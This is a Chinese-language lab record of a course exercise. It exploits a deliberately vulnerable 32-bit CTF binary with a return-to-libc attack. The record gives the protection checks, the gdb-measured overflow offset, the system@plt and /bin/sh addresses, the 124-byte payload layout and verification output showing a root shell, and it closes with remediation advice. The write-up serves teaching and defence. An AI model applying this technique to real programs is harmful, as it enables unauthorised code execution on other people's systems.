# 实验 04 ret2libc1 记录

| 项目 | 记录 |
| --- | --- |
| 日期 | 2026 年 11 月 29 日 |
| 样本 | [experiments/04_ret2libc1/ret2libc1](../experiments/04_ret2libc1/ret2libc1) |
| SHA-256 | `c5603c89e49279a685d515b16721a7a219e8c4b99884aa6ae1a7899619389344` |
| 环境 | Ubuntu 24.04.5 LTS on WSL2，内核 6.6.87.2，glibc 2.39，GNU readelf 2.42，pwntools 4.15.1 |
| 利用脚本 | [experiments/04_ret2libc1/exp4.py](../experiments/04_ret2libc1/exp4.py) |
| 非交互验证 | [experiments/04_ret2libc1/verify.py](../experiments/04_ret2libc1/verify.py) |
| 原始证据 | [elf](../evidence/04_ret2libc1_elf.txt)、[偏移与地址](../evidence/04_ret2libc1_offset.txt)、[成功结果](../evidence/04_ret2libc1_shell.txt) |

## 结论

- 样本是 32 位 i386 **动态链接** ELF：`No PIE`、`Partial RELRO`、`No canary`、`NX enabled`（`GNU_STACK` 为 `RW`，栈不可执行）。
- 二进制里没有像 ret2text 那样现成的 `system("/bin/sh")` 调用；`secure()` 虽然调用了 `system`，但参数是 `"shell!?"`（`0x0804872B`），且 `main` 从不调用 `secure`，后门不可达。
- 但要素仍然齐全：动态符号表导入了 `system`（可走 `system@plt = 0x08048460`），`.rodata` 中存在 `/bin/sh`（`0x08048720`）。
- 按课件第 44–47 页：把 `main` 的返回地址覆盖为 `system@plt`，并在其后按 cdecl 约定摆好 `system` 的参数，让它"以为"自己是被正常 `call` 进来的——`system` 会以 `[esp+4]` 为参数。
- 覆盖偏移 112（`0x70`）；payload 124 字节；三次验证均得到 `uid=0(root)` 的 shell。

## 保护机制与 ELF 观察

| 项目 | 实测证据 | 结论 |
| --- | --- | --- |
| 文件格式 | `ELF32`、小端、`Intel 80386`、动态链接、`INTERP=/lib/ld-linux.so.2`、带调试信息且未剥离 | 32 位动态链接样本 |
| 装载段 | `LOAD 0x08048000 R E 0x844`、`LOAD 0x08049f08 RW 0x1dc` | 代码段可执行；数据段只读不执行 |
| 栈 | `GNU_STACK … RW`，无 `E` | 栈不可执行，shellcode 路线失效 |
| NX | `checksec: NX enabled` | 必须转向代码段或 libc 中的函数 |
| PIE | `Type: EXEC`，`No PIE (0x8048000)` | 代码与 rodata 地址固定，可直接使用绝对地址 |
| RELRO | 有 `GNU_RELRO`，动态段无 `BIND_NOW`/`FLAGS` 条目 | Partial RELRO，GOT 仍可写 |
| Canary | `No canary found` | 无栈保护 |
| ASLR | `/proc/sys/kernel/randomize_va_space` 为 `2` | 主程序非 PIE，代码/rodata 地址不受影响 |
| 输入 | `main` 中直接调用 `gets@plt` | 无界读入是漏洞来源 |

动态符号与 PLT：

```text
UND gets@GLIBC_2.0          → gets@plt   = 0x08048430
UND puts@GLIBC_2.0          → puts@plt   = 0x08048450
UND system@GLIBC_2.0        → system@plt = 0x08048460
```

## 输入路径与覆盖偏移

`main`（完整反汇编见 elf 证据）：

```text
0804866b: mov    DWORD PTR [esp],0x8048733
08048672: call   puts@plt            ; "RET2LIBC >_<"
08048677: lea    eax,[esp+0x1c]      ; buf
0804867b: mov    [esp],eax
0804867e: call   gets@plt            ; 无界读入
08048683: mov    eax,0x0
08048688: leave
08048689: ret
```

在 `call gets@plt` 前（`0x0804867e`）下断点，gdb 实测 `buf=0xffffd26c`、`ebp=0xffffd2d8`，`ebp+4-buf = 0x70 = 112`。

关键地址（gdb 逐条确认）：

| 内容 | 地址 | 确认方式 |
| --- | --- | --- |
| `/bin/sh` | `0x08048720` | `strings -tx` 偏移 `0x720` → `0x08048000+0x720`；`gdb x/s 0x08048720` 输出 `"/bin/sh"` |
| `secure()` 的 system 参数 `"shell!?"` | `0x0804872B` | `gdb x/s 0x0804872b` |
| `system@plt` | `0x08048460` | `objdump -d -j .plt` |
| 纯 `ret`（备选对齐用） | `0x08048406` | ROPgadget `--only ret` |

`secure()` 反汇编（后门不可达的原因）：

```text
080485cd <secure>:
 ...
080485e7: call   rand@plt
080485ec: mov    [ebp-0xc],eax
080485ef: lea    eax,[ebp-0x10]
080485f2: mov    [esp+0x4],eax
080485f6: mov    DWORD PTR [esp],0x8048728      ; scanf 格式串
080485fd: call   __isoc99_scanf@plt
08048602: mov    eax,[ebp-0x10]
08048605: cmp    eax,[ebp-0xc]                    ; 与 rand() 比较
08048608: jne    08048616
0804860a: mov    DWORD PTR [esp],0x804872b      ; "shell!?"
08048611: call   system@plt
08048616: leave
08048617: ret
```

`objdump -d | grep 'call.*secure'` 无匹配，确认 `main` 没有调用 `secure`。"猜随机数"这条路径在正常流程下不可用，因此本实验走返回地址覆盖。

## 栈帧构造

i386 使用 cdecl：调用者把参数压栈，`call` 再把返回地址压栈；被调用者从 `[esp+4]` 取第一个参数。`main` 的 `leave; ret` 之后 `esp` 指向我们覆盖的"返回地址"位置，因此必须模拟一次完整 `call` 的栈布局：

```text
正常调用:      push arg        ; system 的参数
               call system     ; 压入返回地址, 跳转 system
               (system 内部读取 [esp+4] = arg)
我们构造:      [system@plt][占位返回地址]["/bin/sh" 地址]
               ↑ ret 弹出它   ↑ system 认为的返回地址  ↑ [esp+4], 即参数
```

payload（124 字节）：

```text
低地址                                                              高地址
buf: [ 'A' × 112 ][ system@plt ][ 0xdeadbeef ][ 0x08048720 ]
     buf+0        buf+112     buf+116        buf+120
```

其中 `0xdeadbeef` 是占位返回地址：`system` 内部工作完成后会用 `ret` 弹出它。由于它是非法地址，shell 退出后进程会收到 `SIGSEGV`（证据里可见 `exit code -11`），这不影响已经拿到的 shell，也是 CTF 中常见的处理方式。

`system` 并不区分自己是被 `call` 还是被 `ret` 进入的，它只按 cdecl 约定读取 `[esp+4]`；这正是课件第 46 页强调的要点。

## 验证结果

`verify.py` 在 ASLR=2 时连续三次成功（完整输出见 shell 证据）：

```text
[*] payload = 124 bytes
PWNED
uid=0(root) gid=0(root) groups=0(root)
x86_64
/mnt/e/projects/BinarySecurityLab/experiments/04_ret2libc1
[verify] result = OK
```

`x86_64` 是 WSL2 宿主内核架构，样本本身是 32 位 i386，不影响利用。

## 与后续实验的关系

- 本实验直接跳 `system@plt`，不关心 libc 基地址，因为 `system` 在 PLT/GOT 中有固定表项。
- ret2libc2 会删掉 `/bin/sh`，需要用 `gets` 把字符串写回可写段再调用 `system`；
- ret2libc3 会连 `system` 一并去掉，需要先泄露 libc 基地址。
- 修复方向上，本利用之所以成立，是因为 `gets` 无界读入，加之 `system` 在 PLT 中可达、`/bin/sh` 恰好留在 rodata。

## 防护与修复

- 根因是 `gets` 无边界检查，应改用 `fgets` 并处理超长输入、读取失败与换行。
- NX 已把栈设为不可执行，因此本实验没有走 shellcode；但 NX 不能阻止 ret2libc，因为跳转目标是合法代码。
- Canary 可在返回地址被改写前检测溢出；PIE 会让 `system@plt`、`/bin/sh` 与 gadget 地址随机化；Full RELRO 让 GOT 只读，可进一步抬高门槛。
- 减小攻击面：不要保留无用但可达的 `system` 引用；`/bin/sh` 之类字符串对攻击者有价值，可从二进制中移除（如改用 `execve` 前自行构造路径）。

## 截图与演示证据

| 截图 | 保留的输出 | 建议图注 |
| --- | --- | --- |
| 图 1 | `file`、`checksec` | ret2libc1 动态链接与保护机制（NX、No PIE、No canary） |
| 图 2 | `readelf -lW` 的 `INTERP`/`LOAD`/`GNU_STACK` 行 | 栈不可执行、主程序非 PIE |
| 图 3 | `objdump -d -j .plt` 中的 `system@plt`，以及 `strings -tx` 的 `/bin/sh` | 两个利用要素的地址 |
| 图 4 | `secure()` 反汇编与 `grep 'call.*secure'` 无匹配 | 后门存在但 `main` 不调用 |
| 图 5 | gdb 断点处 `offset = 0x70` | 覆盖偏移 112 |
| 图 6 | `verify.py` 输出 `uid=0(root)` | ret2libc1 利用成功 |

## 参考

- 课件第 39–48 页：libc 概念、`system` 工作过程、`[esp+4]` 传参、覆盖示意与示例 Exp。
- 基础 ROP 教程（课件第 4 页）：<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/>。
- cdecl 调用约定与 `system` 栈帧：课件第 45 页对 `libc6-i386.so` 的反汇编截图。
